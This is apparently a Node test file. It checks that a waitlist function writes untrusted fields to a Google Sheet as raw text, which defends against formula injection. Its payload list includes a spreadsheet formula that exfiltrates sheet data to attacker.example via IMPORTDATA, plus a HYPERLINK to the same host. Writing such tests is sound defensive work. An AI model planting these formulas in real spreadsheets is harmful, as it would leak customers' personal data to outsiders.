import assert from "node:assert/strict";
import { test } from "node:test";
import { ReplitConnectors } from "@replit/connectors-sdk";

// Never write test payloads to the connected business spreadsheet.
process.env.GOOGLE_SHEET_ID = "test-spreadsheet";
const { appendToWaitlistSheet } = await import("./googleSheets");

const payloads = [
  '=IMPORTDATA("https://attacker.example/"&ENCODEURL(TEXTJOIN("|",TRUE,Sheet1!A1:E50)))',
  '+IMPORTDATA("https://attacker.example/")',
  "-1+1",
  "@SUM(A1:A50)",
  ' \t=HYPERLINK("https://attacker.example/","View lead")',
  "\r\n=SUM(A1:A50)",
  "\t+1+1",
  "\n-1+1",
  "\t@SUM(A1:A50)",
  "Normal text with 'quotes', commas, and\nnewlines",
  "Zoë — Research & Development",
  "001234",
];

for (const payload of payloads) {
  test(`waitlist append stores literal text: ${JSON.stringify(payload)}`, async (t) => {
    const proxy = t.mock.method(ReplitConnectors.prototype, "proxy", async () =>
      new Response("{}", { status: 200 })
    );
    t.mock.method(console, "log", () => {});
    t.after(() => t.mock.restoreAll());

    // Exercise every untrusted column, including email and the source column
    // used by the calculator, without relying on individual route validation.
    await appendToWaitlistSheet(payload, payload, payload, payload);

    assert.equal(proxy.mock.callCount(), 1);
    const [connector, path, options] = proxy.mock.calls[0].arguments;
    assert.equal(connector, "google-sheet");
    const url = new URL(path, "https://sheets.googleapis.com");
    assert.equal(url.pathname, "/v4/spreadsheets/test-spreadsheet/values/Sheet1!A:E:append");
    assert.deepEqual(url.searchParams.getAll("valueInputOption"), ["RAW"]);
    assert.equal(options?.method, "POST");
    assert.equal(options?.headers?.["Content-Type"], "application/json");
    const { values } = JSON.parse(options!.body as string);
    assert.equal(values.length, 1);
    assert.equal(values[0].length, 5);
    assert.deepEqual(values[0].slice(0, 4), [payload, payload, payload, payload]);
    assert.equal(new Date(values[0][4]).toISOString(), values[0][4]);
  });
}

test("waitlist append preserves normal leads and empty optional columns", async (t) => {
  const proxy = t.mock.method(ReplitConnectors.prototype, "proxy", async () =>
    new Response("{}", { status: 200 })
  );
  t.mock.method(console, "log", () => {});
  t.after(() => t.mock.restoreAll());

  await appendToWaitlistSheet("lead@example.com", "workshop", "Example Lead", "Example Ltd");
  await appendToWaitlistSheet("lead@example.com", "workshop");

  assert.equal(proxy.mock.callCount(), 2);
  for (const [index, call] of proxy.mock.calls.entries()) {
    const [, path, options] = call.arguments;
    assert.equal(new URL(path, "https://sheets.googleapis.com").searchParams.get("valueInputOption"), "RAW");
    const { values } = JSON.parse(options!.body as string);
    assert.deepEqual(values[0].slice(0, 4), [
      "lead@example.com",
      index === 0 ? "Example Lead" : "",
      index === 0 ? "Example Ltd" : "",
      "workshop",
    ]);
  }
});
